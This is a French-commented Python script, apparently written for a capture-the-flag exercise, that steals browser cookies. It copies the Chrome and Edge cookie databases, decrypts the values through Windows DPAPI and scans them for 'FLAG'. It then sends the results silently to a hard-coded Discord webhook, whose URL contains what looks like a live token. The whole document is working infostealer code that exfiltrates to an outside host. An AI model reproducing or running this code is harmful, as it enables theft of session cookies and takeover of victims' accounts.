# steal_cookies.py - Exfiltre cookies Chrome/Edge + cherche FLAG dans les valeurs

import os
import json
import base64
import sqlite3
import win32crypt
import shutil
from datetime import datetime, timezone
import urllib.request

# ===================== CONFIG =====================
WEBHOOK_URL = "https://discord.com/api/webhooks/1459333637093851282/saAB7vkKDgrnUhx9Sm3xNQApr4hYAqiKp-xm82efMSLFONDwCJtjBleh3De4ad_nX5v3"  # Mets ton webhook ici
BROWSER_PATHS = {
    "Chrome": os.path.join(os.environ["LOCALAPPDATA"], r"Google\Chrome\User Data\Default\Network\Cookies"),
    "Edge":   os.path.join(os.environ["LOCALAPPDATA"], r"Microsoft\Edge\User Data\Default\Network\Cookies"),
}

def get_chrome_datetime(chromedate):
    if chromedate != 86400000000 and chromedate:
        try:
            return datetime(1601, 1, 1, tzinfo=timezone.utc) + datetime.timedelta(microseconds=chromedate)
        except Exception:
            return chromedate
    else:
        return ""

def decrypt_cookie(value, key):
    try:
        return win32crypt.CryptUnprotectData(value, None, None, None, 0)[1].decode()
    except:
        return "[ERREUR DECRYPTAGE]"

def steal_browser_cookies(browser_name, cookies_path):
    if not os.path.exists(cookies_path):
        return f"{browser_name} non trouvé ou chemin invalide"

    temp_db = "temp_cookies.db"
    shutil.copy2(cookies_path, temp_db)  # Copie temp car DB lockée

    conn = sqlite3.connect(temp_db)
    cursor = conn.cursor()

    try:
        cursor.execute("SELECT host_key, name, value, encrypted_value, creation_utc, expires_utc FROM cookies")
        cookies = []
        for row in cursor.fetchall():
            host, name, value, enc_value, creation, expiry = row
            if enc_value:
                decrypted = decrypt_cookie(enc_value, None)  # Simplifié - assume DPAPI
            else:
                decrypted = value

            if "FLAG" in decrypted.upper() or "flag" in decrypted:
                cookies.append(f"!!! FLAG POSSIBLE !!! {host} | {name} = {decrypted}")

            elif decrypted:
                cookies.append(f"{host} | {name} = {decrypted[:100]}...")  # Tronqué pour éviter spam

        return "\n".join(cookies[:50]) or "Aucun cookie intéressant trouvé"

    finally:
        conn.close()
        if os.path.exists(temp_db):
            os.remove(temp_db)

def exfiltrate():
    results = []
    for browser, path in BROWSER_PATHS.items():
        cookies_data = steal_browser_cookies(browser, path)
        results.append(f"--- {browser} ---\n{cookies_data}\n")

    message = "\n".join(results)
    if len(message) > 1900:  # Limite Discord
        message = message[:1900] + "\n... (tronqué)"

    data = {"content": f"**Cookies exfiltrés !**\n{message}"}
    try:
        req = urllib.request.Request(WEBHOOK_URL, data=json.dumps(data).encode(), headers={"Content-Type": "application/json"})
        urllib.request.urlopen(req)
    except:
        pass  # Silent fail

if __name__ == "__main__":
    exfiltrate()
